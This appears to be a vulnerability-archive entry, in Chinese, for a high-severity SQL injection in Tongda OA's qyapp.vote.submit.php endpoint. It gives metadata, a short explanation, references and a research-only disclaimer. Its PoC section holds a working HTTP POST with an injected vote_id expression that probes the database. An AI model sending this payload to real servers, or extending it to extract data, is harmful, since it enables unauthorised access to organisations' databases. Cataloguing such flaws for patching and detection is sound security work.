---
title: 通达OA qyapp.vote.submit.php SQL注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: 通达
product: 通达OA
published: '2024-11-20'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/c7bac2be-ccd0-4cde-b89c-6c2ed36b741e
biupoc_url: https://poc.biu.life/ti/-sOPxH0sT2-6HN92MPnMkA96dakLIPaNpcWikAE9a8pxtdFujV_xMEIpwNZtLhfiEYrFYrx8Kk9_ENChqYqnDLDuk4gnhN823A
references:
- https://www.secevery.com/toBugInfo?id=1859196222843961346
- https://zhuanlan.zhihu.com/p/16431373845
- https://zhuanlan.zhihu.com/p/1932214870562047555
- https://zhousa.com/archives/67261.html
---

# 通达OA qyapp.vote.submit.php SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/-sOPxH0sT2-6HN92MPnMkA96dakLIPaNpcWikAE9a8pxtdFujV_xMEIpwNZtLhfiEYrFYrx8Kk9_ENChqYqnDLDuk4gnhN823A) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：通达OA
- **收录日期**：2024-11-20
- **PoC 状态**：Public

## 描述

SQL注入漏洞是指攻击者通过在Web应用程序的输入字段中插入恶意SQL代码，从而绕过应用程序的安全措施，直接对数据库执行非法操作。这种漏洞通常发生在应用程序未对用户输入进行充分验证和过滤的情况下，使得攻击者能够获取、修改或删除数据库中的数据，甚至可能执行服务器上的任意代码。

## PoC

```http
POST /mobile/api/qyapp.vote.submit.php HTTP/1.1
Host:
Content-Type: application/x-www-form-urlencoded

submitData={"a":{"vote_type":"1","vote_id":"if((select 995=995),1,2*1e308)","value":"1"}}
```

独立文件：[`pocs/2024/2024_通达oa-qyapp-vote-submit-php-sql注入漏洞.http`](../../pocs/2024/2024_通达oa-qyapp-vote-submit-php-sql注入漏洞.http)


## 参考链接

- 来源：https://stack.chaitin.com/vuldb/detail/c7bac2be-ccd0-4cde-b89c-6c2ed36b741e
- https://www.secevery.com/toBugInfo?id=1859196222843961346
- https://zhuanlan.zhihu.com/p/16431373845
- https://zhuanlan.zhihu.com/p/1932214870562047555
- https://zhousa.com/archives/67261.html
